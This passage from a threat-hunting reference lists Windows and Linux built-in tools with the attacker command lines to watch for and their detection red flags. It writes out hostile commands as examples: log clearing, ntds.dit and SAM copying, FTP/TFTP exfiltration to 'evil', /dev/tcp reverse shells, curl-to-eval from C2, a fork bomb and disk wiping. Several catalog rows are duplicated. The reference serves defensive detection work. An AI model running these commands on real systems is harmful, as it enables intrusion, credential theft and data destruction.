bcdedit /set {default} bootstatuspolicy ignoreallfailures
```
Red flags: Recovery settings disabled fleet-wide, correlate with vssadmin/wbadmin activity.

**wevtutil**
```
wevtutil cl Security
wevtutil cl "Windows PowerShell"
wevtutil cl "Microsoft-Windows-PowerShell/Operational"
```
Red flags: Missing logs where they should exist, Security 1102, System 104 ("log file was cleared"), gaps in the timeline of one specific log only.

**fsutil**
```
fsutil file createnew C:\Windows\Temp\notes.txt:evil.exe 0
```
Red flags: `createnew` with `:stream` syntax in writable dirs, hunt with `Get-Item -Stream *` and `streams -s`.

**attrib**
```
attrib +h +s +r C:\Users\Public\payload.exe
```
Red flags: Hidden+system files in Public/Temp, use `dir /a` or `Get-ChildItem -Force` to see them.

**icacls**
```
icacls C:\target /grant Everyone:F /t /c
icacls C:\target /reset /t /c
```
Red flags: `Everyone:F` grants on shares/endpoints, mass recursive `/reset` breaking access, icacls run by unusual accounts.

**takeown**
```
takeown /f C:\file /a /r /d y
```
Red flags: Recursive `takeown` on shares or protected dirs.

**esentutl**
```
esentutl /y /vss C:\Windows\NTDS\ntds.dit
esentutl /y /vss C:\Windows\System32\config\SAM
```
Red flags: `esentutl /y /vss` on DCs/endpoints, ntds.dit appearing in Temp/Public, frequently scripted into `vssadmin create shadow` chains.

**forfiles**
```
forfiles /p C:\Windows\Temp /m *.exe /c "cmd /c @path"
forfiles /p C:\ /m shell.exe /s /c "C:\Temp\shell.exe"
```
Red flags: `forfiles` spawning cmd/powershell/payloads, rare in legit enterprise scripts.

**makecab / expand**
```
makecab C:\Users\Public\payload.exe staging.cab
expand staging.cab -F:* C:\Windows\Temp
```
Red flags: CAB files in writable dirs, expanding unsigned cabs, hunt with `Get-ChildItem *.cab`.

**wscript / cscript**
```
cscript.exe //nologo C:\Users\Public\p.vbs
wscript.exe C:\Users\Public\p.js
```
Red flags: `//nologo` (silent), scripts in Temp/Public, script write times matching the intrusion, parents like Office/browser.

**ftp**
```
echo open evil 21> s.txt & echo user a b>> s.txt & echo put data.zip>> s.txt & echo quit>> s.txt & ftp -s:s.txt
```
Red flags: `ftp -s:` command files, outbound FTP from data-heavy hosts, `s.txt`-style scratch files.

**tftp**
```
tftp -i evil GET payload.exe
tftp -i evil PUT data.zip
```
Red flags: Any TFTP use in a modern enterprise, UDP 69 traffic.

**nltest**
```
nltest /dclist:contoso.local
nltest /domain_trusts /all_trusts
```
Red flags: nltest from non-IT hosts, `/dclist` bursts (spraying), trust enumeration before Kerberoasting/pass-the-ticket.

**runas /savecred**
```
runas /savecred /user:DOMAIN\admin cmd.exe
```
Red flags: `/savecred` (stores hashed creds in the user's vault), runas on compromised hosts, correlate with 4648 explicit-logon events.

**xcopy / robocopy**
```
xcopy C:\sensitive D:\share\ /e /h /y
robocopy C:\data \\server\share\ /E /R:1 /W:1
```
Red flags: Large recursive copies to removable drives or cloud-mapped shares, robocopy with `/R:1 /W:1` (fast, no retry, attacker pattern).

### Sysinternals Quick Reference

**autorunsc**
```
autorunsc64 -accepteula -a * -c -m -s | Out-File autoruns.csv
```
Red flags: Entries in Temp/Public, unsigned entries, non-Microsoft persistence with recent dates, `-m` hides Microsoft entries so what remains is the attack surface, `-s` verifies signatures.

**procmon**
```
procmon64 /AcceptEula /BackingFile C:\evidence\procmon.pml /Quiet
```
Red flags: Filter for Operation `Process Create`, `CreateFile` with Result `NAME COLLISION` (file creation), `RegSetValue` (persistence writes), `TCP Connect`/`UDP Send` (C2). Short traces around a known event beat long ones.

**sigcheck**
```
sigcheck64 -accepteula -a -h -vt -m C:\suspect.exe
```
Red flags: Unsigned or newly-signed binaries, VT hits, manifest requesting admin, hash mismatch vs. vendor.

**streams**
```
streams64 -accepteula -s C:\Users\Public
```
Red flags: ADS on executables/scripts, `Zone.Identifier` missing on downloaded files, large stream sizes.

**procexp**
```
procexp64 /accepteula
```
Red flags: Unsigned processes, processes in unexpected sessions, injected DLLs in legit processes, "Verify Signatures" failures on core binaries.

**pslist**
```
pslist64 -accepteula -t
```
Red flags: Trees where Office/browser -> cmd -> powershell -> rundll32 (proxy chains).

**psservice**
```
psservice64 -accepteula \\target query
```
Red flags: Services with Temp/Public binaries on remote hosts, service state changes outside maintenance windows.

**logonsessions**
```
logonsessions64 -accepteula
```
Red flags: Interactive sessions at odd hours, sessions under service accounts, multiple sessions from one user.

**tcpview**
```
tcpview64 /accepteula
```
Red flags: Established connections from system processes to foreign IPs, connections that persist across user logoffs.

**accesschk**
```
accesschk64 -accepteula -uwcqv "Everyone" C:\Windows\Temp
```
Red flags: `Everyone`/`Users` write access to system dirs, writable Program Files entries.

**sdelete**
```
sdelete64 -accepteula -s -z C:\
```
Red flags: **sdelete loads a kernel driver and registers a service**: hunt Sysmon event 6 (driver load) and System 7045/4697 for names containing `sdelete`/`sysinternals`, bulk `-z` (zero free space) on volumes = evidence destruction or data wipe.

### Registry Persistence Keys

| Key | What to check |
|---|---|
| `HKCU\Software\Microsoft\Windows\CurrentVersion\Run`, `RunOnce` | Per-user startup values |
| `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run`, `RunOnce`, `RunOnceEx` | Machine-wide startup values |
| `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run` | Policy-pushed startup, attacker-appendable |
| `HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows\CurrentVersion\Run` | 32-bit mirror of Run, often missed |
| `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon\Shell` / `Userinit` | Replaces the logon shell / userinit, runs before the desktop |
| `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows\AppInit_DLLs` (+ Wow6432Node) | DLL loaded into every GUI process at startup |
| `HKLM\SYSTEM\CurrentControlSet\Services\<name>\ImagePath` | Service binary path, temp payloads or argument tricks |
| `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\<exe>\Debugger` | Hijacks a target exe's launch to run anything |
| `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\<exe>\GlobalFlag` + `SilentProcessExit` | Runs a "monitor" process when the target exits, stealth persistence |
| `%APPDATA%\Microsoft\Windows\Start Menu\Programs\Startup` (user), `C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp` (common) | Startup-folder shortcuts/scripts, runs at logon |
| `HKLM\SYSTEM\CurrentControlSet\Control\Lsa\Authentication Packages` / `Security Packages` | Loads DLLs into lsass, full-system credential access |
| `HKCR\txtfile\shell\open\command`, `HKCR\batfile\<Place Holder>`, `HKCR\exefile\shell\open\command`, `HKCR\mscfile\<Place Holder>`, `HKCR\lnkfile\<Place Holder>` | Shell open-command hijacks, payloads run on double-click |

**Query examples**
```
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Run"
reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Run" /s
reg query "HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnceEx" /s
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Shell
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Winlogon" /v Userinit
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Windows" /v AppInit_DLLs
reg query "HKLM\SOFTWARE\Wow6432Node\Microsoft\Windows NT\CurrentVersion\Windows" /v AppInit_DLLs
reg query "HKLM\SYSTEM\CurrentControlSet\Services" /s /v ImagePath | findstr /i "temp programdata public appdata"
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options" /s /v Debugger
reg query "HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options" /s /v GlobalFlag
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Lsa" /v "Authentication Packages"
reg query "HKLM\SYSTEM\CurrentControlSet\Control\Lsa" /v "Security Packages"
reg query "HKCR\txtfile\shell\open\command" /ve
reg query "HKCU\Software\Microsoft\Windows\CurrentVersion\Explorer\Shell Folders" /v Startup
```
**PowerShell equivalent**
```powershell
Get-ItemProperty 'HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\Run','HKCU:\Software\Microsoft\Windows\CurrentVersion\Run','HKLM:\SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce','HKCU:\Software\Microsoft\Windows\CurrentVersion\RunOnce' | Format-List
```
Red flags: Values pointing to Temp/Public/AppData, `-enc`/base64 in value data, Debugger values on any exe, Userinit/Shell not the default (`userinit.exe,` / `explorer.exe`), AppInit_DLLs populated, Authentication Packages beyond defaults (`tspkg`, `wdigest`, `kerberos`, `msv1_0`, `schannel`, `pkinit`, `negoexts` on modern systems, verify against baseline).

### Event Log Triage Table

| Log channel | Event IDs | What it detects |
|---|---|---|
| Security | 4624 | Successful logon, LogonType: 3=network, 9=runas, 10=RDP, 4=service, 2=interactive, correlate source IP |
| Security | 4625 | Failed logon, spraying/brute force |
| Security | 4634 | Logoff |
| Security | 4648 | Explicit credential logon, runas, PSRemoting with creds, mapped drives |
| Security | 4672 | Special privileges assigned, admin logon, pair with 4624 |
| Security | 4688 | Process creation, needs "Audit Process Creation", **command line only if GPO "Include command line" is set** |
| Security | 4697 | Service installed, needs "Audit Security System Extension" |
| Security | 4720 | User account created |
| Security | 4728 | Member added to security-enabled global group |
| Security | 4732 | Member added to security-enabled local group |
| Security | 1102 | Audit log cleared |
| System | 7045 | New service installed |
| System | 7036 | Service state change (start/stop) |
| Windows PowerShell | 400 / 403 / 600 | Engine start/stop, provider start, always on, engine runs per user/time |
| Microsoft-Windows-PowerShell/Operational | 4103 | Module logging, pipeline commands (GPO-gated) |
| Microsoft-Windows-PowerShell/Operational | 4104 | Script block logging, full script text incl. de-obfuscated payloads (GPO-gated) |
| Microsoft-Windows-PowerShell/Operational | 4105 / 4106 | Script block invoke start/stop |
| Microsoft-Windows-TaskScheduler/Operational | 106 | Task registered |
| Microsoft-Windows-TaskScheduler/Operational | 129 | Task ran (created process) |
| Microsoft-Windows-TaskScheduler/Operational | 141 | Task deleted, cleanup after use |
| Microsoft-Windows-TaskScheduler/Operational | 200 / 201 | Task action started / completed |
| Microsoft-Windows-WMI-Activity/Operational | 5857 | WMI provider loaded |
| Microsoft-Windows-WMI-Activity/Operational | 5858 | WMI provider error, frequent with malicious consumers |
| Microsoft-Windows-WMI-Activity/Operational | 5860 | Temporary event consumer registered |
| Microsoft-Windows-WMI-Activity/Operational | 5861 | Permanent event consumer registered |
| Microsoft-Windows-Sysmon/Operational | 1 | Process creation with full command line (needs Sysmon config) |
| Microsoft-Windows-Sysmon/Operational | 3 | Network connection |
| Microsoft-Windows-Sysmon/Operational | 6 | Driver loaded (sdelete, malicious kernel drivers) |
| Microsoft-Windows-Sysmon/Operational | 7 | Image loaded, DLL injection visibility |
| Microsoft-Windows-Sysmon/Operational | 8 | CreateRemoteThread, injection primitive |
| Microsoft-Windows-Sysmon/Operational | 11 | File created, payload drops |
| Microsoft-Windows-Sysmon/Operational | 13 | Registry value set, persistence writes |
| Microsoft-Windows-Sysmon/Operational | 22 | DNS query, C2 domain resolution |
| Microsoft-Windows-Windows Defender/Operational | 1116 | Malware detected |
| Microsoft-Windows-Windows Defender/Operational | 1117 | Remediation action taken |
| Microsoft-Windows-Windows Defender/Operational | 1118 | Remediation action failed (non-critical) |
| Microsoft-Windows-Windows Defender/Operational | 1119 | Remediation **critical error**: the one that matters |
| AppLocker | 8002 | EXE/DLL allowed (8003 = would have been blocked, audit mode) |
| AppLocker | 8004 | EXE/DLL blocked |
| AppLocker | 8005 / 8007 | Script/MSI allowed/blocked, covers `.ps1` |

### Network & Process Triage

**netstat**
```
netstat -naob
```
Red flags: Established connections from system processes to foreign IPs, repeated `SYN_SENT` (scanning), listeners on ephemeral/high ports.
```
netstat -ano | findstr ESTABLISHED
```
Red flags: Many ESTABLISHED to one remote IP (aggregation), `TIME_WAIT` floods (rapid connections = beaconing).

**route print**
```
route print
```
Red flags: Unexpected routes to remote subnets, default gateway changed, routes via VPN/tunnel adapters that should not exist.

**arp -a**
```
arp -a
```
Red flags: Unknown MACs, one MAC answering for many IPs (spoofing/pivoting), stale entries for decommissioned hosts.

**ipconfig /displaydns**
```
ipconfig /displaydns
```
Red flags: C2 domains, typosquats of legit brands, DGA labels, cross-check with Sysmon 22.

**nbtstat**
```
nbtstat -A 10.0.0.5
```
Red flags: Name lookups from non-IT hosts in bursts (network mapping).

**tasklist**
```
tasklist /v /m
```
Red flags: Odd window titles, processes running as users they shouldn't, unexpected DLLs loaded into svchost.

**wmic process**
```
wmic process where "name='powershell.exe'" get ProcessId,ParentProcessId,CommandLine /format:list
```
Red flags: `-enc` blobs, `-w hidden`, parents that are Office/browser processes.

**Get-CimInstance**
```powershell
Get-CimInstance Win32_Process -Filter "name='powershell.exe'" | Select-Object ProcessId,ParentProcessId,ExecutablePath,CreationDate,CommandLine | Format-List
```
Red flags: CreationDate minutes before the first malicious event, ParentProcessId pointing to a dead process, ExecutablePath empty.

**Test-NetConnection**
```
Test-NetConnection evil.example.com -Port 443 -InformationLevel Detailed
```
Red flags: Successful connection to known-bad, also test `-Port 5985`/`5986` to confirm PSRemoting reachability for lateral movement checks.

**netsh trace**
```
netsh trace start capture=yes tracefile=C:\evidence\cap.etl maxsize=512
netsh trace stop
```
Red flags: DNS/HTTP beaconing patterns in the capture, convert ETL frames with `etl2pcapng` or Microsoft Network Monitor for analysis.

**Get-Process**
```powershell
Get-Process -IncludeUserName | Where-Object { $_.Path -match 'temp|programdata|public' } | Select-Object Id,ProcessName,UserName,Path,StartTime | Format-Table -AutoSize
```
Red flags: Any process running from Temp/Public/ProgramData, combine `StartTime` to anchor the intrusion time and `Get-CimInstance` for the parent.

# 2. Linux

This section has three parts: **Tool Catalog A-Z** (every native Linux tool with its suspicious flags), **Tool Details A-Z** (deep dives on the most-abused tools) and **Hunting Playbook** (triage commands by topic).

## 2.1 Native Tool Catalog A-Z, Suspicious Parameters

Native Linux command-line tools on mainstream distributions (Debian/Ubuntu, RHEL), listed A-Z with the flags attackers abuse. Third-party tools are marked.

| Tool | Normal purpose | Suspicious flags / parameters | Attacker use (why it is a red flag) |
|---|---|---|---|
| : (null builtin) | No-op that always succeeds | `:(){ :\|:& };:` | The canonical fork bomb body uses `:` recursion, instant endpoint DoS |
| alias | Define command shortcuts | `alias ls='cat /etc/passwd'`<br>`alias sudo='<Place Holder>'`<br>`alias cd='sh /tmp/x.sh'` | Substitutes malicious code into everyday commands, rc-file alias persistence, fake `sudo`/`su` capture |
| anacron | Runs missed cron jobs after boot | `/etc/anacrontab` | Delayed-execution persistence |
| apt | High-level Debian frontend | `apt install -y pkg`<br>`apt download pkg`<br>`apt source pkg` | Installs changed/malicious packages, `source` fetches upstream code to build trojan locally |
| apt-cache | Query package index | `search`<br>`show`<br>`policy`<br>`madison` | Recon: enumerates installed/installable software (tool discovery before an attack) |
| apt-get | Scriptable Debian frontend | `apt-get install -y pkg`<br>`--force-yes`<br>`update`<br>`download` | Same as apt, `--force-yes` auto-approved (removed in apt >= 2.2, so its use implies an old box or crafted cmdline), mirror poisoning via `sources.list.d/` |
| arp (legacy, net-tools) | ARP cache manipulation | `-s <ip> <mac> arp -d -i eth0` | Manual ARP injection = ARP-spoofing/MITM setup, `-d` flushes cache to disrupt or force re-resolution, static MAC mapping to impersonate gateway |
| at | One-shot job scheduler (atd) | `at now + 1 min -f /tmp/payload.sh`<br>`at -q <letter>`<br>`at -t YYYYMMDDhhmm` | One-off execution, private queue letter hides job from default `atq` listing |
| atq | List queued at jobs | `atq -q <queue>` | Enumerate scheduled jobs / verify implant |
| atrm | Delete queued at jobs | `atrm <jobid>` | Delete scheduled-job evidence |
| auditctl | Configure kernel audit rules | `-e 0`<br>`-D`<br>`-a never,exit -S all`<br>`-R <file>` | Blinds the host's native event source before any malicious action |
| aureport | Summarize audit logs | `-au`<br>`-l`<br>`-x`<br>`-u` | Same recon of audit posture, learn admin login patterns |
| ausearch | Search audit event logs | `-i -m USER_LOGIN`<br>`-ua <user>`<br>`-x <exe>`<br>`-k <key>`<br>`-ts/-te <range>` | Recon: map exactly what auditd records, then time or filter activity to evade it |
| awk | Field-oriented text processing language | `-F:`<br>`$3==0`<br>`BEGIN{system(<Place Holder>)}`<br>`-v` | Parse `/etc/passwd`/`/etc/shadow`/authorized_keys for creds, `BEGIN{system()}` executes shell at startup (incl. reverse shells) |
| awk | Text-field processing | `BEGIN{system("cmd")}`<br>`'cmd' \| "/bin/sh"` | `system()` and pipe-to-sh execute shell commands from data/argv, fileless-ish code exec |
| awk (gawk/mawk) | Field-based text processing | `'BEGIN{s="/inet/tcp/0/IP/PORT";<Place Holder>}'`<br>`-v var=`<br>`system("cmd")` | gawk `/inet/tcp/` opens real sockets, diskless reverse shell, one-liners transform data to evade greps |
| base32 | Encode data in base32 alphabet | `-d`<br>`-w 0`<br>`-D` | Alternate alphabet defeats detections tuned for base64 |
| base64 | Encode/decode binary↔text | `-d`<br>`-w 0`<br>`-i`<br>`-D`<br>`-b 0` | Encode payloads/C2 blobs to evade signatures, `base64 -d` stages decoded binaries to disk, long inline blobs in one-liners |
| basenc | Encode/decode in many alphabets (coreutils ≥ 9.0) | `--base58btc`<br>`--z85`<br>`--base64url`<br>`--base32hex`<br>`--base2lsbf`<br>`-d`<br>`-w 0` | Exotic encodings (base58/z85/base2) invisible to regex/scanner rules, tool's presence on old hosts is itself odd |
| bash (invocation, the shell binary, not a builtin) | Command interpreter | `bash -c 'cmd'`<br>`bash -i`<br>`bash --rcfile /tmp/evil`<br>`bash --noprofile --norc`<br>`bash -s` | `-c` from stdin pipelines (`curl x \| bash`), `-i` interactive shell without a TTY (reverse shells), `--rcfile` loads attacker rc, `--noprofile --norc` skips user env (evasion/cleanup) |
| batch | Run job when load average is low (at b-queue) | `batch -f /tmp/payload.sh` | Delays execution to dodge peak-visibility windows |
| blkid | Print block-device metadata | `-p`<br>`-o value`<br>`-s <tag>`<br>`-U`<br>`-L`<br>`-c <cache>` | Recon, verify UUID spoofing took effect (after `tune2fs -U`) |
| busctl | systemd D-Bus client | `busctl call`<br>`list`<br>`introspect`<br>`monitor`<br>`--user` | systemd-bus method calls, `monitor` sniffs bus traffic (credential-adjacent), introspection for recon |
| bzip2 | High-ratio compression | `-c`<br>`-d`<br>`-9` | Same staging/exfil pattern, detection gap vs gzip |
| bzip2 | Compress (block-sorting) | `bzip2 -9 -k file` | High-ratio compression of exfil data |
| cat | Concatenate/print files | `/etc/shadow`<br>`/etc/passwd`<br>`/proc/kcore`<br>`/proc/self/environ`<br>`/dev/sd*`<br>`cat > /tmp/.x <<'EOF'` | Dump credential/secret files, read raw disk or memory, write payloads via heredoc |
| chage | Change password-aging policy | `chage -M -1 <user>`<br>`-E -1`<br>`-d 0`<br>`-l` | Persistence for backdoor accounts, recon of password policy |
| chattr | Set immutable/append-only flags (ext2/3/4) | `+i`<br>`+a`<br>`-i`<br>`-a`<br>`-R` | Immutable malware/cron/SSH keys/logs so cleanup fails even as root, append-only logs cannot be truncated, strip flags (`-i`) before own cleanup. No-op on tmpfs/overlayfs (`/tmp`, `/dev/shm`, containers) |
| chattr | Change ext file attributes | `+i`<br>`+a`<br>`+A`<br>`-R` | `+i` immutable locks malware/persistence files against removal, `+a` append-only guards attacker files/logs, defeats cleanup |
| chcon | Change SELinux file context (type) | `chcon -t bin_t`<br>`-t httpd_sys_script_t`<br>`-t httpd_sys_rw_content_t`<br>`-R` | Retag malware with an allowed SELinux type so it executes despite policy (SELinux bypass), relabel webroot to allow script exec, needs root, SELinux-only |
| chgrp | Change file group | `chgrp -R`<br>`chgrp root`<br>`0`<br>`chgrp www-data` | Align group to legitimize files, share access across accounts post-compromise |
| chkconfig | RHEL legacy: manage SysV runlevel services (legacy, replaced by systemctl) | `chkconfig --add <name>`<br>`<name> on`<br>`--level 345 <name> on`<br>`--list` | Boot persistence on RHEL 6/older, service inventory |
| chmod | Change file mode bits | `chmod 777`<br>`chmod +x`<br>`chmod 4755`<br>`chmod u+s`<br>`chmod -R 777` | Make payloads executable, setuid on root-owned copied shell = root shell (classic privesc), world-writable web roots |
| chown | Change file owner/group | `chown -R`<br>`chown root:root`<br>`0:0`<br>`chown www-data` | Mask dropped files as root-owned/legit, match service owner for web execution |
| chpasswd | Bulk-update passwords from stdin | `echo 'user:pass' \| chpasswd`<br>`chpasswd -e`<br>`-c SHA512` | Change root/many users' passwords in one pipe, reset-account attacks |
| chroot | Change root directory (`util-linux`, native) | `chroot /jail /bin/sh`<br>`chroot . /bin/sh` | Restricted FS view, breakout primitives (saved fd/fchdir) if already root |
| chsh | Change a user's login shell | `chsh -s <any-binary> <user>`<br>`chsh -s /bin/bash` | Swap user's shell for a malicious script/binary running with their privileges |
| cp | Copy files/dirs | `-p`<br>`-a`<br>`--preserve=timestamps,mode,ownership`<br>`/tmp`<br>`/dev/shm`<br>`cp /bin/sh /tmp/x` | `cp -p` copies a benign file's times to timestomp the copy, stage payloads in writable paths, duplicate setuid-capable binaries |
| cpio | Copy in/out archives | `find /data \| cpio -o > d.cpio`<br>`cpio -idv < in.cpio` | Stage files for transfer, extraction may honor absolute paths (arbitrary write) |
| cron | System-wide scheduler (daemon) | `/etc/cron.d/`<br>`/etc/crontab`<br>`/var/tmp` | Root persistence without touching user crontabs |
| crontab | Edit user crontab | `crontab -e`<br>`-u <user> -e`<br>`-r`<br>`-l`<br>`@reboot`<br>`/tmp/`<br>`base64 -d \| sh` | Persistent execution, purge own crontab to hide |
| curl | Transfer data from/to URLs | `-o /tmp/.x -O -k -s -S -e -A --referer --user-agent --proxy socks5:// -x -d @file --data-binary @file -F --upload-file -T -C - --max-time -r -o /dev/null -L --limit-rate -w "%{http_code}" --retry --retry-all-errors --cacert -K --config` | Staging second-stage payloads, `-o` to odd dotfile paths, `-k` skips TLS validation (evasion), `-s` hides progress (evasion), `--proxy`/SOCKS pivoting, POST via `-d/-F` for C2 beaconing and exfil, `-K` reads config (config-based abuse) |
| cut | Extract fields/columns per line | `cut -d: -f1 /etc/passwd`<br>`-c` | User enumeration from passwd/shadow, field-parsing of stolen structured data |
| dbus-send | Send D-Bus method calls | `--system`<br>`--dest=<Place Holder>`<br>`--print-reply` | Invokes systemd/daemon methods (`StartUnit`, transient units) for persistence, enumerates bus names (recon) |
| dd | Low-level block copy/convert | `if=/dev/zero`<br>`if=/dev/urandom`<br>`of=/dev/sd*`<br>`if=/dev/sd*`<br>`of=/var/log/<Place Holder>`<br>`bs=`<br>`count=`<br>`seek=`<br>`conv=noerror,sync` | Wipe logs/partitions, raw disk/partition copy for exfil, read `/proc/kcore`, zero-fill free space to kill recovery |
| dd | Low-level block copy | `of=/dev/sdX`<br>`if=<img>`<br>`bs=`<br>`count=`<br>`seek=`<br>`conv=notrunc`<br>`status=none` | `dd if=evil.mbr of=/dev/sda` = bootkit install, whole-disk wipe, copy disk to image for exfil, write to `/dev/mem` |
| debugfs | Interactive ext fs debugger | `-w`<br>`-R <cmd>`<br>`-f <cmdfile>`<br>`-s <sb>` | `-R "lsdel"` recovers deleted creds/files, `-w` edits inodes/superblock, `logdump` reads journal for prior data |
| depmod | Rebuild module dep files | `-b <dir>`<br>`-C <cfg>`<br>`-F <System.map>` | Regenerate modules.dep to cover a planted `.ko`, rebuild after hiding module in custom dir |
| /dev/tcp (bash/ksh93, NOT dash/sh or zsh) | Pseudo-device: open a TCP socket via file-redirection syntax | `bash -i >& /dev/tcp/H/P 0>&1`<br>`exec 3<>/dev/tcp/H/P`<br>`cat /etc/passwd > /dev/tcp/H/P`<br>`(echo > /dev/tcp/H/P) 2>/dev/null && echo open` | Reverse shell with zero binaries, exfiltrate files to C2, bash-only TCP connect-scan as a built-in `nc` replacement |
| /dev/udp (bash only) | Pseudo-device: UDP socket via redirection | `exec 3<>/dev/udp/H/P`<br>`printf '<Place Holder>' >&3`<br>`bash -i >& /dev/udp/H/P` | UDP/DNS exfil and covert channel, less monitored than TCP |
| df | Report filesystem usage | `df -T`<br>`df -h` | Identify mounted devices (`/dev/sd*`) for raw-disk exfil/destruction, tmpfs vs ext4 tells if chattr immutability will work |
| dig | DNS lookup (BIND) | `@8.8.8.8 -p 5353 -t TXT -t ANY -x +short +noall +answer -c CH -q txt.example.com` | DNS tunneling/exfil via TXT records, custom `@server`/`-p` port to attacker DNS, `+short` minimal output for scripted beacon loops, `-x` reverse lookups for recon |
| dmesg | Read kernel ring buffer (/dev/kmsg) | `dmesg -c`<br>`dmesg -C` | Wipe kernel messages, read kernel/HW info |
| dmesg | Print kernel ring buffer | `-c`<br>`-w`<br>`-T` | `dmesg -c` erases boot/module-load evidence, leak kernel pointers when `kernel.dmesg_restrict=0` |
| dmidecode | Dump DMI/BIOS tables | `-t <type>`<br>`-s <string>`<br>`-d <memfile>` | Direct /dev/mem read (unusual, strong signal), hardware/VM fingerprinting |
| dnf | Modern RHEL frontend (yum4) | `dnf install ./evil.rpm`<br>`install --nogpgcheck`<br>`config-manager --add-repo URL` | Same as yum, `--add-repo` silently drops an attacker repo config |
| dpkg | Low-level Debian installer | `-i evil.deb`<br>`--unpack --force-all`<br>`--root`<br>`-x` | `-i` runs `preinst/postinst/postrm` scripts as root, no signature check by default, malicious .deb = instant root exec |
| dumpe2fs | Dump superblock/group info | `-h`<br>`-i <img>`<br>`-b` | Forensic timeline: fs creation time, UUID, mount count prove hidden-fs creation |
| e2fsck | Check ext fs | `-y`<br>`-n`<br>`-f`<br>`-b <superblock>` | Recover deleted data, `-n` read-only recon of hidden images, repair attacker-damaged fs |
| ebtables | Bridge-layer (L2) filtering | `-A FORWARD -p IPv4 -j DROP -A INPUT -j DROP -F` | L2 filtering to block/blind bridge-connected hosts or MITM on bridges, flush (`-F`) rules to evade bridge filtering |
| egrep | Extended-regex grep alias, legacy (deprecated in GNU grep 3.8) | `-r`<br>`-i`<br>`-l` | Identical credential-hunting behavior to `grep -E`, legacy surface often missed by alerting |
| env | Run command with modified environment | `-i`<br>`LD_PRELOAD=/tmp/x.so`<br>`LD_LIBRARY_PATH=` | `env -i` bypasses proxy/timeout env, LD_PRELOAD hijacks libc for stealth keylogging/cred theft |
| env | Set env vars and run a program | `env -i cmd`<br>`env -S 'cmd args'`<br>`env LD_PRELOAD=/tmp/x.so cmd` | Clean env evades env-based detections, `LD_PRELOAD` loader hijack, `-S` obfuscates argv |
| eval | Expand then execute a string as shell commands | `eval "$(curl -s http://C2/x.sh)"`<br>`eval $(base64 -d <<< '<Place Holder>')`<br>`eval $USER_INPUT`<br>`eval "$(wget -qO- http://C2/p)"` | Fileless staging: pulls script over HTTP and executes without touching disk, obfuscated base64 payloads, user input into eval = injection |
| exec | Replace current shell process with another program (no fork) | `exec /bin/sh -i`<br>`exec bash -i`<br>`exec -a /bin/ls /tmp/evil`<br>`exec -c /bin/sh`<br>`exec 3<>/dev/tcp/HOST/PORT` | Drops into interactive shell on a login/connection channel, `-a` spoofs argv[0] to masquerade, fd redirection over TCP enables reverse shell |
| expect | Automates interactive programs (Tcl) | `-c 'spawn <Place Holder>; expect "pw"; send <Place Holder>'` | Scripted answering of interactive prompts, brute/pass-the-password SSH, interactive shells without a PTY |
| export | Set env var for current and child processes | `export PATH=/tmp:$PATH`<br>`export LD_PRELOAD=/tmp/rootkit.so`<br>`export PS1='$(id; whoami)'`<br>`export PROMPT_COMMAND='cmd'`<br>`export HISTFILE=/dev/null`<br>`export X=$(base64 -w0 /etc/shadow)` | PATH hijack runs /tmp binaries instead of `ls`/`su`, LD_PRELOAD injects rootkit into every process, PS1/PROMPT_COMMAND run code per prompt, env smuggle of stolen data for exfil |
| faillock | View/reset pam_faillock counters | `faillock --user <u> --reset`<br>`--user <u>`<br>`--dir <path>` | Wipe brute-force evidence after a successful login-guessing campaign |
| fdisk | Partition table editor | `-l` | Recon disk layout for data-hiding, scripted repartition |
| fgrep | Fixed-string grep alias, legacy (deprecated in GNU grep 3.8) | `-r`<br>`-F`<br>`-l` | Literal-string search over credential/log files, no regex escaping needed |
| find | Search files by name/type/time | `-perm -4000`<br>`-perm -u=s`<br>`-exec cmd {} \;`<br>`-newermt`<br>`-mtime`<br>`/ -name "*shadow*"`<br>`*key*`<br>`*.conf`<br>`2>/dev/null` | Locate setuid binaries (privesc recon), hunt cred files, `-exec` runs commands from find, identify files touched in attack window |
| find | Search files by name/perm/time/size | `-exec`<br>`-execdir`<br>`-ok`<br>`-delete`<br>`-perm -4000`<br>`-perm -o w`<br>`-newermt`<br>`-printf` | Enumerate setuid/world-writable/credential files, `-exec/-execdir` = arbitrary command execution per match, `-delete` = mass destruction |
| findmnt | List mounts (tree) | `-o`<br>`-R`<br>`-t`<br>`-S <src>`<br>`-J` | Spot odd bind mounts, stray proc/tmpfs, exec-enabled mounts |
| firewall-cmd | firewalld (RHEL-family) front-end | `--add-rich-rule='rule family="ipv4" source address=<c2> accept' --add-port=4444/tcp --permanent --runtime-to-permanent --panic-on --reload` | Rich rules to whitelist C2 or open high ports, `--panic-on` blocks all traffic (disruption), `--runtime-to-permanent` persists attacker rules |
| flatpak | Sandboxed desktop app packaging | `flatpak install --user --from evil.flatpakref`<br>`override --filesystem=host` | `--from` installs from attacker ref, `override` widens sandbox to full filesystem/host access |
| flock | Hold advisory file lock (`util-linux`, native) | `flock -n /var/lock/x -c 'cmd'`<br>`flock -w 5 /tmp/l -c 'cmd'` | Single-instance mutex for malware/coinminer to avoid duplicate detections |
| ftp | Legacy plaintext file transfer | `-i -n -v -s:scriptfile -p`<br>`--no-prompt` | Scripted exfil (`-s` script on Windows, on Linux use `-i -n` non-interactive), plaintext creds sniffable, passive/active mode confusion for firewall evasion |
